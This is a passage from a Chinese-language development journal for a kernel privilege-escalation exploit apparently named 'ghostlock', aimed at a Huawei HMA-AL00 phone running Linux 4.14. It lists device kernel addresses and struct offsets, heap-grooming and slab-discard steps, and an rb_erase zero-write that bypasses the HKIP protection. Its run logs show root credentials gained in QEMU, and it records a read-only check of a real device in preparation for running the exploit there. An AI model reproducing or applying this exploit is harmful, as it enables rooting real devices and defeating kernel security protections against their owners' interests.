"内核指针高字节恒为 0xff" 互斥 ⇒ 一笔同时满足两者在数学上不可能。

反过来，原来的**两笔位图写成立**正是利用了"内核指针第 5 字节恒为 0xff"来置位、
并让母指针落在 `empty_zero_page`。⇒ **保留现有 2 笔位图写，不要再试省这一笔。**

同轮副产物：捕获第 3 次独立复现（`SLIDE=0xc71400000`，`kallsyms MATCH`，
`random_table` 算出的 slide 与之一致 `agree=1`）。

### 设备构建的交接（`work/diag/progress-A.md`）

不用改代码，只用 `-D` 覆盖：

| 宏 | 设备值（`work/ota/Image-hma.kallsyms`） |
|---|---|
| `GL_LINK_RT_SCHED_CLASS` | `0xffffff800a35b430` |
| `GL_LINK_RANDOM_TABLE` | `0xffffff800b662220` |
| `GL_LINK_INIT_CRED` | `0xffffff800b3d4060` |
| `GL_LINK_EMPTY_ZERO_PAGE` | `0xffffff800b873000` |
| `GL_LINK_HKIP_UID` / `GL_LINK_HKIP_GID` | `0xffffff800ba71000` / `0xffffff800ba72000` |
| `GL_TASK_PID_OFF` | `0x5f8` |
| `GL_OFF_REAL_CRED` / `GL_OFF_CRED` | `0x7a8` / `0x7b0` |
| `GL_OFF_MM_OWNER` | `0x328` |

设备侧读回仍走 B 的管道通道。

---

## 九·二十九补、AF_UNIX `MSG_PEEK` 的 skb/页存活语义（`piperead` 源码核对）+ drain 方案的两个约束

结论：**PEEK 不消费、不加页引用；32 KiB 页只在 skb 最后引用被丢弃时释放。**
只要进程常驻、socketpair 两端 fd 都不关、命中那条报文不被消费，页就一直有效
⇒ 捕获之后可以继续用同一页做后续 5 笔写。

依据（`build/Code_Opensource/kernel/`）：

- `net/core/datagram.c:183-205 __skb_try_recv_from_queue()`：`MSG_PEEK` 时只做
  `refcount_inc(&skb->users)`，**不 `__skb_unlink`**；
- `net/unix/af_unix.c:2238` 无条件 `skb_free_datagram()` = `consume_skb()`
  （`net/core/datagram.c:329`），而 `consume_skb()` 在 `skb_unref()` 为假时直接返回
  （`net/core/skbuff.c:710-717`）⇒ users 2→1，skb/head 都不释放；
- 页（32448B kmalloc_large order-3 块 = `skb->head`）只在
  `skb_release_data()→skb_free_head()→kfree(head)`（`net/core/skbuff.c:558-586`）释放。

**三条释放触发**：① 非 PEEK 的 `recv` 消费了那条报文；② `unix_dgram_disconnected()`
的 `skb_queue_purge()`（`af_unix.c:469-472`）——**对端 socket 关闭/断开**时触发；
③ `unix_sock_destructor()` purge（`af_unix.c:487-490`，close/进程退出）。

### 对 drain 方案的两个硬约束

1. **命中后发送端与接收端都不能关**——②是"对端关闭"就会清接收队列，不只是自己 close。
2. **PEEK 是每 socket 的游标**（`af_unix.c:2225 sk_peek_offset_fwd`，
   `include/net/sock.h:586-608`）：要逐报文走队列，必须**一次 PEEK 整个 32448 字节**
   （拷满才前进到下一条）；非 PEEK 的 `recv` 会回退游标；`size < len` 时只拷 size
   并置 `MSG_TRUNC`，报文其余不动。
   ⇒ 正确走法：**反复用 32448 字节缓冲 PEEK 逐条前进，命中即停，全程不消费**。

### 附：两段 groom 设备版的首个运行样本（`pipe-dev-r1.log`）

`NULL pointer dereference at 0x38`（= `rt_mutex_waiter->lock`），发生在 **stage1 的 probe 写验证**，
是设备配置单段 **`r24–r32` 5/9 里那 4 次 reclaim miss** 之一（groom 本身正常：`slot=23/36`、
order-3 free 156→27），不是两段设计的问题。该构建留作 A 的 drain 方案失败时的兜底。

---

## 九·三十补、★★ **设备形态构建在 QEMU 跑通完整零符号链路（AF_UNIX drain 读回）** 2026-12-14

运行：`work/logs/scap-drain-r3.log`。构建 = **设备形态**：AF_UNIX order-3 32448B 载荷、
`GL_HDR=0`、`GL_NO_KALLSYMS`、**无 xattr、无管道、无第二段 groom**。

```
[groom] discard guard: mm slabs 60 -> 59 ok=1
[capture] unix scan: peeks=355 dropped=354 hit socket=25 changed=11
          (datagram left queued, page stays alive)
[capture]   +0x1550 (kernel 0x1550): 0xffffffc269c11800 -> 0xffffff8237dcdca0
[capture] FT.sched_class @payload+0x1550 = 0xffffff8237dcdca0 (sent 0xffffffc269c11800)
[capture] DRAIN-CAPTURE-OK slide=0x22e800000 2MB_aligned=1
[probe] vsize(after)=... WRITE-LANDED
[gl] SLIDE-CHAIN slide=0x22e800000 => random_table / init_cred / empty_zero_page /
     hkip_uid / hkip_gid
[gl] SYMBOL-SOURCE: none (GL_NO_KALLSYMS build)
[proof] wrote path#0 (uid=0)
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=927
```

**lead 独立核验**：5 个派生地址减 `build/kout-arm64/System.map` 链接时值
**全部 = 0x22e800000**（2 MB 对齐），5/5 一致 ⇒ 派生地址确实是运行时地址。
全程 0 处 oops/panic。

### 关键设计点（已解决）

- **先捕获、后链写**：命中那条报文**留在队列**（`dropped=354` 只消费无关报文），
  页保持存活 ⇒ 随后 5 笔链写继续用同一页并拿到 PROOF。
  这解决了 `piperead` 源码核对里"PEEK 不消费 ⇒ 页不释放"的可行性问题。
- **drain 的两个坑**（`capture` 修复，已记）：调用长度必须 `SPRAY_BYTES=32448`
  （曾传 `XATTR_PAYLOAD=32700` ⇒ 全部 peek 被 `n<len` 跳过，即 scap-r11 的假象）；
  AF_UNIX 组显式 `-DGL_HDR=0`、xattr 组显式 `-DGL_HDR=0x20`。
- **discard guard 判定点**定在 **tight spray 之后**；本序列 7 次里 **4 次靠它避免 panic**。

### 交付物

- `build/ghostlock-dev-unix-nosym`：设备版（AF_UNIX drain 读回 + 设备常量 + 零符号源），
  sha256 `cba65be8ca3450cc0287680c16f8c2e7332cd3b3d34e50e9c1d4553d80aec0f2`，
  `strings | grep -cE '^/proc/kallsyms|^/syms.txt'` = 0；
- `build/ghostlock-unixcapture`：QEMU 验证版。

### 剩余风险（真机）

"**丢弃已发生、但那块 32 KiB 被别的分配接走**"这一类仍会 panic（本序列 2/7）；
真机上 `discard guard` 因 slabinfo 不可读而失效 ⇒ 只能靠重试/重启。

---

## 九·三十一补、★ **S2-free 叶子清零 HKIP 绕过于 QEMU 跑通（2026-12-15/16）**

方案（v6，经 review-kernel / review-impl 两轮独立审查 ACCEPT，仅 QEMU 阶段：
**本轮未对真机执行任何操作**）：

- 不再依赖 pipe/S2 字节写。新增 `gl_write_zero8()`：伪造 waiter 的
  `tree_entry.__rb_parent_color = addr - 8`、`rb_left = rb_right = NULL`。
  `rb_erase` 走 Case 1 `!tmp` 分支（`rbtree_augmented.h:175-191`）：
  `parent = __rb_parent(addr-8) = addr-8` 非空 →
  `__rb_change_child()`（`:133-144`）读 `parent->rb_left`（QEMU task+0x6F8 /
  设备 task+0x600 = stack_canary），不等时
  `WRITE_ONCE(parent->rb_right, NULL)` → **8 字节零写到 `addr`**
  （`task+0x6F0`@QEMU / `task+0x5F8`@设备，清 pid+tgid）。parent 非空使
  `root->rb_node` 保持 0，`rt_mutex_enqueue` 在空树正常插入；`pc` 低 bit=0
  （RB_RED）⇒ `rebalance=NULL`，不进 `____rb_erase_color`。此形态与旧的
  `value=0`（`tmp=target` → 污染 root → enqueue 走 task 字段 panic，`gl-cred-r31`）
  不同。
- HKIP 分支新增 `GL_HKIP_PID_ZERO_COLLAT`（与 DIRECTMAP/PID_ZERO 互斥
  `#error`）。受害任务 `task` 必须是 write1 从 boot_id 读出的 B（`mm->owner`），
  不是 W 线程。清零前后用 boot_id oracle 对同一地址读回：
  BEFORE 必须等于 `g_gl_pid_b` 的小端 4 字节 hex，AFTER 必须为 `00000000`；
  任一失败立即 `gl_park_safe`，不写 cred、不置 state=2。
- `carrier` 硬门（glstage.c）：waiter 线程立即记录 `g_carrier_errno`；
  `gl_write` 在 `sched_setattr` 前校验期望（mcast：`rc==-1 && errno==EADDRNOTAVAIL`；
  QEMU erec：`rc==0`），不满足直接返回 -1、不进入 walk。删除了 sched_nice 后
  恒假的 `g_carrier_rc==-EFAULT` 检查。
- capture fail-closed：`capture_unix_drain`/`capture_xattr_diff` 仅当
  `leaked != sent_sc`、canonical、slide 2MB 对齐时才设 `g_cap_slide`，否则
  清 0 并打印失败原因；NOKALLSYMS 地址派生块对非对齐/零 slide 不再派生，
  直接 `pause()`。
- `proc_do_uuid` 低字节门禁：`proc_do_uuid` 在 `uuid[8]==0` 时会
  `generate_random_uuid()`（`drivers/char/random.c:2145-2146`），而 write1 与
  oracle 的附带写都把同一 target 地址写进 `data+8`。因此 write1 之前统一检查
  `((g_gl_random_table + GL_BOOTID_SLOT) & 0xff) != 0`（QEMU 0xb8、设备 0x68），
  为 0 则 park。
- 进程硬化：`ksnitch.c` 在 `setgid(2000); setuid(2000)`（:419，commit_creds 会清
  pdeath）之后、泄漏前重新 `prctl(PR_SET_PDEATHSIG, SIGKILL)`；`ghostlock.c`
  父进程启动时屏蔽 SIGHUP/SIGINT/SIGTERM/SIGPIPE；活子进程 B 在 write1 前通过
  `shared->harden_req/harden_status` 握手执行
  `prctl(PDEATHSIG,0)+setsid+sigfillset/sigprocmask`，仅 live B（target leaker A
  不做，保留 pdeath 由父进程显式 SIGKILL 回收）。链失败/成功分支一律 park，
  不 exit/kill B。
- proof 判据：`gl_proof_signal` 在打印 MARK 前、仅当 `getuid()==0` 时执行
  `open("/proc/self/stat")` 作为 HKIP gate（`acl_permission_check` 的
  `hkip_check_uid_root` 在 SELinux 的 `security_inode_permission` 之前，
  `fs/namei.c:303-310` vs `:462`；HKIP 失败时 SIGKILL 在返回用户态前投递，
  不会打印 gate/MARK）。gate 行打印 getuid/open 返回值/errno。

### QEMU 正向通过（**scap-null-r7.log**）

构建：`exploit/build/ghostlock-scap-null`（QEMU 默认链接期符号与 QEMU 偏移，
AF_UNIX 32448B 设备形态，`GL_NO_KALLSYMS`，`GL_HKIP_PID_ZERO_COLLAT`，
`GL_TASK_HKIP_INDEX_OFF=0x6F0`，无 S2）。关键行：

```
[groom] discard guard: mm slabs 60 -> 59 ok=1
[capture] DRAIN-CAPTURE-OK slide=0xe34a00000 2MB_aligned=1
[gl] SLIDE-CHAIN slide=0xe34a00000 => random_table=... init_cred=...
[gl] live child hardened (PDEATHSIG=0, setsid, signals blocked) before write1
[gl] write1 (read mm->owner) rc=0
[gl] boot_id after write1: c00f1e38-e7ff-ffff-...
[gl] HKIP-PID0-COLLAT oracle rc=0 BEFORE=a0030000-a003-0000-...
[gl] HKIP-PID0-COLLAT zero8 rc=0 AFTER=00000000-0000-0000-...
[gl] HKIP-PID0-VERIFY: pid bytes 00000000 rc=0 -> PASS
[gl] write2/3 rc=0/0
[proof] hkip-gate open(/proc/self/stat)=4 errno=0 getuid=0 euid=0
MARK_UID0 uid=0 euid=0 pid=928
[proof] open /tmp/proof-uid0.txt -> 4 errno=0
[proof] wrote path#0 (uid=0)
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=928
[gl] child status: Uid:	0	0	4294967271	0
[gl] child status: CapEff:	0000007fffffffff
[gl] CLEANUP(bootid-restore): boot_id data -> ... rc=0; parking for ever
```

- 计数：`Kernel panic`=0、`Unable to handle`=0、`UID root escalation`=0、
  `[gl] hkip bit`=0、`[s2]`=0。
- BEFORE `a0030000` = pid 928 (0x3a0) 小端；AFTER 前 8 字节 `00000000` 直接证明
  `task+0x6F0` 的 pid 槽被清零；`hkip-gate` 的 `fd=4 getuid=0` 证明 cred 确实
  已变成 init_cred 且 HKIP 放行；child status 的第三字段 `4294967271` =
  write2/3 对 `init_cred+8` 的附带写污染（既有 A4 现象），同时 `CapEff` 全位，
  是 cred 写入生效的独立证据。
- 注意：父进程 `RESULT: uid=2000 euid=2000` 是父进程自身（子进程 B 才是目标），
  不是失败；`/proc/self/stat` 的 Pid 仍是旧值（来自 struct pid），不是 pid 槽
  读回，读回只认 `HKIP-PID0-VERIFY`。
- 验收口径：QEMU 正向必须同时看到 `hkip-gate` 行且 `getuid=0`、`open` 返回
  `fd>=0`（拒绝把 `EMFILE`/`ENFILE`/`ENOMEM` 等 pre-path 错误当作 gate 通过；
  设备上 SELinux 允许在 HKIP 检查之后返回 `EACCES`，此时 gate 行仍视为 HKIP
  已执行），再配合 `MARK_UID0`/`[proof] wrote`；child status 的 `Uid`/`CapEff`
  只作 cred 指针写入旁证，不证明 B 存活或 HKIP 放行。

### 真 HKIP 负向通过（**scap-null-hkipneg-r1.log**）

构建：`exploit/build/ghostlock-scap-null-hkipneg`（同上，但定义
`GL_HKIP_COLLAT_NEG_SKIP_ZERO`，跳过 oracle/清零写，仍 write1；单独一次 QEMU boot）。
ksnitch_main 以 root 读 `/proc/slabinfo` 后 `setuid(2000)`，QEMU 日志确认
`[ks] uid=2000`；该 `commit_creds→hkip_update_xid_root(new)` 清掉 B 的 root 位。
`write2/3 rc=0/0` 后 B 得 init_cred 但 pid 仍为 927，proof gate 触发 HKIP：

```
[gl] HKIP-PID0-COLLAT NEG-SKIP: zero write intentionally skipped (pid stays 927) ...
[gl] write2/3 rc=0/0
... UID root escalation! (pid 927) x3
[gl] child status: Uid:	0	0	4294967255	0
[gl] child status: CapEff:	0000007fffffffff
[gl] CLEANUP(bootid-restore): ... rc=0; parking for ever
```

- `hkip-gate`/`MARK_UID0`/`[proof] open`/`[proof] wrote` 计数均为 **0**；
  `Kernel panic`/`Unable to handle` 为 0（B pid 非 0，do_exit 安全）。
- 这证明：(a) QEMU 的 HKIP 检查真实生效；(b) B 的 root 位确实在 setuid(2000) 后
  被清掉；(c) 正向的 `HKIP-PID0-VERIFY PASS + gate + MARK + proof` 不是假阳性；
- 关于日志中 `UID root escalation!` 后仍出现的 `child status: Uid: 0 0 ...`：
  B 被 HKIP SIGKILL 后成为 zombie，**父进程没有 `waitpid` 它**；`exit_creds()`
  只在 task_struct 引用计数归零（父进程 reap）时调用（`kernel/fork.c:452-454`），
  所以 zombie 仍保留 cred 指针，status 显示 root 是 **zombie 的 cred 残留**，
  不能当作“B 存活”或“HKIP 未杀”的证据；也正因此此时并未发生
  `put_cred(init_cred)` 两次（不能据此推断 usage 4→2）。
- 该测试目标仍要求**单独一次 QEMU boot**：代码中的 `/tmp/.gl-boot-once`
  标记（`ghostlock.c:4965-4992`）禁止同 boot 二次 cred 交换；这一约束来自
  boot-once 标记，而不是 init_cred 引用计数。
- 静态串口径：正向 `ghostlock-scap-null` 与 0x6F8 负向
  `ghostlock-scap-null-neg` 含 `HKIP-PID0-VERIFY`/`hkip-gate`；`hkipneg` 因
  `GL_HKIP_COLLAT_NEG_SKIP_ZERO` 在预处理阶段排除了 BEFORE/AFTER 分支，**不含**
  `HKIP-PID0-VERIFY`，其特征串是 `HKIP-PID0-COLLAT NEG-SKIP`（验收脚本不要对
  hkipneg 要求 VERIFY 串）。

### 失败轮次中的机制检验

- `work/logs/scap-null-r3.log`：live child leak 300s 超时（state=0）→ 无有效
  slide → 打印 `SLIDE-CHAIN: no valid 2MB-aligned captured slide ... parking BEFORE
  any write1/oracle` 并停驻；**验证了 C3 fail-closed**，未进入链写。
- 本轮多次 `discard guard ok=0`（`ABORT-NO-DISCARD`，正常退出）；`scap-null-r2.log`
  与 `scap-null-neg-r2.log` 为 `guard ok=1` 但 tight spray 未命中目标页 → 第一个
  probe write 处 `NULL pointer dereference at 0x38` panic（既有 2/7 风险，非新代码）。
- 0x6F8 BEFORE 负向通过（`work/logs/scap-null-neg-r9.log`）：
  `HKIP-PID0-COLLAT oracle rc=0 BEFORE=0003415e-...`（task+0x6F8=stack_canary，
  非 pid 小端）→ `HKIP-PID0-VERIFY: FAIL (BEFORE readback mismatch: pid=928
  expected prefix a0030000, got 0003415e) -> parking` →
  `CLEANUP(hkip-before-fail): ... rc=0; parking for ever`。计数：`write2/3`=0、
  `MARK_UID0`=0、`hkip-gate`=0、`[proof]`=0、`child status`=0、`Kernel panic`=0、
  `Unable to handle`=0、`UID root escalation`=0。说明 BEFORE 硬门在错误偏移下
  立即失败并 park，未进入清零/cred/状态发布；B 的 real_parent 虽被 oracle 附带写
  破坏，但父进程不读 status、不杀 B，故无后续解引用。

### 本轮新增/修改的构建目标

- QEMU：`ghostlock-scap-null`（正向）、`ghostlock-scap-null-hkipneg`（真 HKIP 负向）、
  `ghostlock-scap-null-neg`（BEFORE 硬门负向）；
- 设备：`ghostlock-dev-unix-null`（设备常量/偏移 + mcast 0x58 + AF_UNIX，无 S2，
  **仅编译，未在真机执行**）。
- 旧目标 `ghostlock-scap-full`、`ghostlock-scapq-full`、`ghostlock-dev-unix-nosym`
  均编译通过；`scripts/verify-offsets.py` 110/110。

### 设备阶段仍未解决/未验证（不得据本轮 QEMU 通过放行真机）

1. G1：mcast 载体在真机的栈几何与 `setsockopt` 的 SELinux 许可尚未实测
   （`--carrier-only` 已从 S2 宏移出，可用；PASS 只看 copy 后 `-EADDRNOTAVAIL`，
   但**不能**证明 waiter 几何命中）。
2. SELinux：`init_cred.security = SECINITSID_KERNEL`，B 在 kernel SID 下的
   `open("/proc/self/stat")`/proof 文件写入/父进程 status 读可能需要单独验证；
   必要时启用预开 status fd 或 console 判据。
3. `task->pid=0` 后任何致命信号（SIGKILL/OOM）都会使 `do_exit()` 命中
   `!tsk->pid` panic（`kernel/exit.c:784-785`）；已屏蔽可捕获信号并清 PDEATHSIG，
   SIGKILL/OOM 残余无法消除，只能避免主动杀 B/父进程。
4. 设备 boot-once 标记持久化、proof 文件路径（父进程未读 `/data/local/tmp`）、
   旧成功判据与文档更新；以及真机 `discard guard` 不可观测（失败即 panic）。
5. 设备 uid2000 下 `ksnitch_main` 的 `/proc/slabinfo` 依赖：QEMU 由 root 启动、
   在 slabinfo 读取后才 setuid(2000)；设备以此前日志为据，仍需复核。

## 九·三十二、★ Groom 目标页确定性丢弃 + AF_UNIX head/frag 双副本（2026-12-16）

### 背景：groom-v4 之前为什么只有 ~0.20

在 S2-free 链的 17 次 QEMU 启动里，全链成功只有 3 次（r7、hkipneg-r1、
neg-r9）。拆开看：

- fixed-geom（`GL_FIXED_GEOM=1`）不分配 boundary，但 `pre_count=34`；
- 目标页成员的 pad/freeze/释放窗口仍按 `slot=(mm-S)/896` 当分配顺序，而
  `CONFIG_SLAB_FREELIST_RANDOM=y` 会打乱页内 freelist；
- `post[0..35]` 在 spray 前被全部杀掉（与源码注释“released after the burst”
  矛盾），使相邻块提前空闲；
- 窗口内有 kill/printf/slab sysfs 读取；fixed drain 因 ballast 只有 16 个 slab，
  prefill 13 后只剩 3 个有效 drain push，final drain 索引越界（日志 `final drain
  pushes: 0`）；
- guard 只看全局 `mm_struct` slab 数，无法确认丢弃的是目标页。

据此设计的 groom-v1..v8 经 `review-kernel` / `review-impl` 多轮独立审查
（v1/v2/v3/v5/v6/v7 均为 REJECT，v8 两审均 ACCEPT）后实现。

### v8 实现要点

1. **目标页构造**：fixed-geom `pre_count = objects_per_slab - 1 = 35`；删除
   pad；删除 slot 在 pad/freeze/窗口中的使用。目标 slab 是
   `pre[r..34] + A + post[0..r-1]`，释放窗口按分配顺序
   `pre[0..34] + post[0..34]`（`a_pos=35, first=0, last=70`），**保留
   `post[35]` 与 live child B**；不再声称 post35 防止物理 buddy 合并。
2. **A-last（CPU2）**：
   - A 泄漏成功后立即 `pin_threads(A, CPU2)` 并核对全部 1025 线程；
   - 所有 fork 完成、prefill 13 次后打开 `/proc/A/mem`（失败即 pause
     fail-closed）；
   - 窗口前 A 存活时 `drop_active_mm`；窗口内逐个 kill/wait `pre[0..34]` 与
     `post[0..34]`（CPU2 pinned sleeper，首次目标成员 free 把目标 slab 冻结在
     CPU2）；此时目标只剩 A（inuse=1）；
   - kill A、waitpid、两次 `drop_active_mm`；memfd 的 `mm_count` 保持 A 的
     `mm_struct` 不释放；
   - 16 次 ballast drain push（`GL_BALLAST=1152=32 slabs`，
     `GL_FIXED_DRAIN_PUSHES=16`，prefill s=0..12，drain s=13..28），把目标页
     解冻到 node partial list（inuse=1，不丢弃）；
   - CPU2 `close(A memfd)` 为最后一次 `mmdrop`→`free_mm`→`kmem_cache_free`，
     目标 inuse 1→0 且 `nr_partial>=min`，`__slab_free` 直接 discard；close
     之后到第一组 `sendmmsg` 之间**无 printf/sysfs/buddy/其他分配**。
   - 删除旧的 A 早杀、`pre[freeze_idx]`、extra pre/post[0] 控制、spray 前
     `kill_processes(post,36)`、fixed `dw` wave、fixed final drain。
3. **ksnitch 重试与状态协议**：
   - geometry（`/proc/slabinfo`）与 MemTotal（`/proc/meminfo`）在首次
     `setuid(2000)` 前读取并缓存（显式 valid 标志）；重试不再依赖 root-only
     文件；meminfo 失败打印 warning。
   - 所有已建 phase A/C pile 的失败返回前 `drop_pile()`（阈值失败、calloc slow、
     phase C rebuild、calloc cons、ncons 不足、model rejected），失败路径释放
     slow/cand/cons、`munmap(arena)`、`munmap(g_pile)`；成功路径释放 transient
     并 `munmap(arena)`，保留 `g_pile` 与 1025 个 waiter 线程（A-last 需要）。
   - 内部 attempt 的 `state=-1` 是瞬态；子进程循环结束必写终态 `-2/-3`；
     父进程只等 `state==0||state==-1`，仅 `state==1&&mm` 成功，终态/超时才失败；
     fixed 等待 `GL_KS_WAIT_MS=1500000ms`（live 与 A 两处）。
   - fixed 下 live child B 失败（终态/超时/start rc）不再继续 A：kill/wait B、
     关 l2.mem_fd、munmap sh2 后 `goto fail_before_leak`（该标签不触碰尚未声明
     的 pre/post/seeds/shared/payload），避免未初始化解引用。
4. **AF_UNIX 32448B 报文真实布局与双副本**：
   - 内核 `unix_dgram_sendmsg`（4.14.116）：`SKB_MAX_ALLOC=16064`；
     len=32448 时 `data_len=PAGE_ALIGN(32448-16064)=16384`，`header_len=16064`。
     head `alloc_skb(16064)` 是 16384 字节（order-2，16KiB）；frag 的
     `npages=4` 直接选 order-2（order-2 失败才退化为 4×order0）。因此每个报文是
     两块 16KiB order-2，head 内容=message[0..16064)，frag=message[16064..32448)。
   - 目标 slab 基址 S 是 32KiB 对齐的 order-3 基址；fake page 所需字段都落在 S
     起前 ~0x1558 内；当 S 作为 order-2 块被分配时，它可能是某个报文的 head
     （payload offset 0）或 frag（payload offset 16064）。v8 在
     `GL_SPRAY_ORDER3 && GL_HDR==0` 下对同一 S 调两次 `gl_build_page`：先
     offset0（长度 XATTR_PAYLOAD），再 offset `SPRAY_FRAG_OFF=16064`（长度
     16384），并有静态断言 `SPRAY_BYTES==32448`、`SPRAY_FRAG_OFF==16064`、
     `SPRAY_FRAG_OFF+0x1558<SPRAY_BYTES`、`SPRAY_FRAG_OFF+16384<=XATTR_PAYLOAD`。
   - `capture_unix_drain` 对 head/frag 两个 `CAP_SCLASS` 候选分别与对应 sent
     比较；恰好一个满足 canonical/changed/2MB 对齐才采用，两个都通过/歧义/无
     changed 都 fail-closed（`g_cap_slide=0`）；日志记录 `hit_copy=head|frag`，
     frag 的 kernel 偏移减 `SPRAY_FRAG_OFF`。
   - **已知残余**：frag order-2 分配失败→4×order0 的回退不被双副本覆盖；目标
     discard 后的物理 buddy 合并/被其它分配偷走仍不被 guard 识别（guard 只看
     slab 数下降）。本轮验收把 guard-ok 后首写 panic 计入统计，不宣称消除。

### g4 中间基线（修复目标丢弃、尚未双副本/重试修复；10 次）

日志 `work/logs/scap-null-g4-r1..r10.log`（cortex-a76，每轮 ~200-771s）：

- 全链成功 **4/10**（r2、r5、r7、r9）；groom 到达 8/10；
- guard ok **8/8**（目标页确定性丢弃）；guard ok 后首写 panic **4/8**
  （r1、r4、r8、r10，均在 probe write 处 NULL deref at 0x38）；
- leak 失败 2/10：r3 的第 1 次 A 尝试失败后，retry 2/3 打印
  `cannot read mm_struct geometry from /proc/slabinfo`（setuid 后 slabinfo 不可读）；
  r6 的 A 在 300s 父等待内未完成（state=0 超时）。
- 本批所有到达 groom 的轮次都出现 `fixed window: released=70 ... drain pushes=16`。

### v8 实测结果（2026-12-16）

**正向**：`work/logs/scap-null-v8-r1..r10.log`（每轮独立 QEMU boot，
cortex-a76、8 vCPU、2GiB、glargs 同上）**10/10 全链成功**：

- 时间：108、173、353、334、771、188、399、253、203、303 秒；
- guard ok **10/10**；A/live leak abort **0/10**；guard ok 后首写 panic **0/10**；
- `hit_copy=frag` 5 次（r1、r2、r3、r5、r10），`hit_copy=head` 5 次
  （r4、r6、r7、r8、r9）——同时验证了 head/frag 两条捕获路径；
- r5 记录 `[ks] leak attempt 1/3 failed, retrying` 后
  `[ks] leak succeeded on attempt 2`，且全程 `cannot read mm_struct geometry`
  计数为 0，验证 geometry 缓存使内部 retry 真正生效；
- 10 份日志逐项通过：`fixed window: released=70 ... drain pushes=16`、
  `discard guard ... ok=1`、`DRAIN-CAPTURE-OK ... 2MB_aligned=1`、
  `HKIP-PID0-VERIFY: pid bytes 00000000 rc=0 -> PASS`、`write2/3 rc=0/0`、
  `hkip-gate open(/proc/self/stat)=<fd>=... errno=0 getuid=0 euid=0`、
  `MARK_UID0 uid=0`、`[proof] wrote path#0`、`CLEANUP(bootid-restore)`；
  `Kernel panic`/`Unable to handle`/`UID root escalation`/`[gl] hkip bit`/`[s2]`
  均为 0。

**真 HKIP 负向**：`work/logs/scap-null-v8-hkipneg-r1.log`（目标
`ghostlock-scap-null-hkipneg`，112s）：`HKIP-PID0-COLLAT NEG-SKIP`、`write2/3
rc=0/0`、`UID root escalation!` ×3；`MARK_UID0`/`hkip-gate`/`[proof]` 计数 0，
`Kernel panic`/`Unable to handle` 0，guard ok、fixed window released=70/drain16、
`DRAIN-CAPTURE-OK` 均出现。

**BEFORE 硬门负向**：`work/logs/scap-null-v8-neg-r1.log`（目标
`ghostlock-scap-null-neg`，349s）：`DRAIN-CAPTURE-OK`（hit_copy=head）→
`HKIP-PID0-VERIFY: FAIL (BEFORE readback mismatch: pid=927 expected prefix
9f030000, got 00f4fb62) -> parking` → `CLEANUP(hkip-before-fail) ... parking
for ever`；`MARK_UID0`/`hkip-gate`/`[proof]` 0、`Kernel panic`/`Unable to
handle` 0、escalation 0。

**构建**：`ghostlock-scap-null`（sha256
`5ce842bd41672b2c71c75e7979168e9aec18611c74fc94fa66d9c7c1551594fc`）、
`ghostlock-scap-null-hkipneg`（`d0bcd7821e953987a926674bb10fa7f4d9b8866a4119c311a1366b352ac5026f`）、
`ghostlock-scap-null-neg`（`a09414da0a4eca5c4941ca01b16bf796af5a3a7b56d7d65081b9ad18b2c9e539`）、
`ghostlock-dev-unix-null`（`660db55ad446dbc3cb2f431847df67a3a97a8ae5f1ee69002b8bb697c1578af0`）均构建；旧目标
`ghostlock-scap-full`、`ghostlock-scapq-full`、`ghostlock-dev-unix-nosym` 编译通过；
`python3 scripts/verify-offsets.py` 110/110。

### 真机阶段（未执行；设备门禁仍在）

本轮仍**未执行任何真机写入/exploit**。v8 只改善 QEMU 证据；设备侧仍受
G1 载体几何/SELinux mcast、kernel SID proof 通道、`task->pid=0` 后 SIGKILL/OOM
`do_exit` panic、boot-once 持久化标记、以及首次 `/proc/slabinfo` 读取权限
（设备 uid2000 历史日志显示可读，但需复核）等门禁约束。另新增两项本方案残余：
frag order-2 失败退化为 4×order0 时双副本不覆盖；目标页 discard 后的物理
buddy 合并/被偷走风险（guard-ok 首写 panic 统计为 0/10，但未证明消除）。

## 九·三十二补、★ 真机 v8 执行准备与 ADB offline 阻断（2026-12-16）

### 真机前新增的代码（受独立审查后实现）

1. **SELinux 无关的 B proof marker**：`struct shared_result` 新增
   `kernel_proof_stage/uid/euid/gate_fd/gate_errno`；B 在 HKIP gate
   （`open("/proc/self/stat")`，允许返回 EACCES）之后、MARK 之前写字段，
   最后以 RELEASE 写 `stage=1`。若 HKIP 在 gate 中 SIGKILL B，stage 保持 0。
   父进程仍在 shell SID，在 `state=2` 后以 ACQUIRE 轮询 10s，打印
   `[gl] B_PROOF_MARKER stage=1 uid=.. euid=.. gate_fd=.. gate_errno=..`
   （超时打印 `stage=0`）；B/父继续 park，不 kill。
2. **设备 H6 等待**：`ghostlock-dev-unix-null` 目标增加
   `-DGL_KS_WAIT_MS=3600000`（设备 MemTotal≈5.7GB 的 H6 span，1h/子进程）；
   QEMU 目标仍 1500s。
3. 新二进制 sha256（v9 marker 版）：
   - `ghostlock-scap-null`：`346e02312b476e1e5870f24d2231ffb252c5002cc86bea553cbc165e1b47b01e`
   - `ghostlock-scap-null-hkipneg`：`ce700ce701a627e0878f2c6b31fc5517039049ac33fc1facd2fc898345ea3094`
   - `ghostlock-scap-null-neg`：`9ae21d272089c22a814ae1fab5ac77098a8ba385cd90bd5796fca39ea937436c`
   - `ghostlock-dev-unix-null`：`e30ab4917b436ff1ae4f75b687b57a892bd5f7f7ad625109c4db8489d416bfe8`

### QEMU marker 回归（`work/logs/scap-null-v9-*.log`）

- 正向 `scap-null-v9-r1/r2/r3.log`：3/3 全链成功（127/399/152s），均出现
  `B_PROOF_MARKER stage=1 uid=0 euid=0 gate_fd=4 gate_errno=0` 与
  `DRAIN-CAPTURE-OK`/`HKIP-PID0-VERIFY PASS`/`write2/3 rc=0/0`/`MARK_UID0`/
  `proof wrote`；hit_copy 均为 head。
- 真 HKIP 负向 `scap-null-v9-hkipneg.log`：`B_PROOF_MARKER stage=0 (10s timeout)`，
  无 stage=1/MARK/gate；`UID root escalation!`×3；hit_copy=frag；无 panic。
- BEFORE 负向 `scap-null-v9-neg.log`：`HKIP-PID0-VERIFY FAIL` + `CLEANUP(hkip-before-fail)`，
  无 marker/MARK/gate；无 panic。

### 真机只读预检（2026-12-16 21:xx）

- adb：`192.168.1.4:5555`，HMA-AL00 / HWHMA；Android 10 build
  `HMA-AL00 10.1.0.163(C00E160R1P8)`；Linux 4.14.116 #1 SMP PREEMPT
  Wed Jan 24 01:16:33 CST 2024 aarch64。
- shell：`uid=2000(shell) gid=2000`，SELinux Enforcing `u:r:shell:s0`；
  `/proc/slabinfo` 可读（mm_struct 896/36/8）；`/proc/meminfo` MemTotal≈5.74GB；
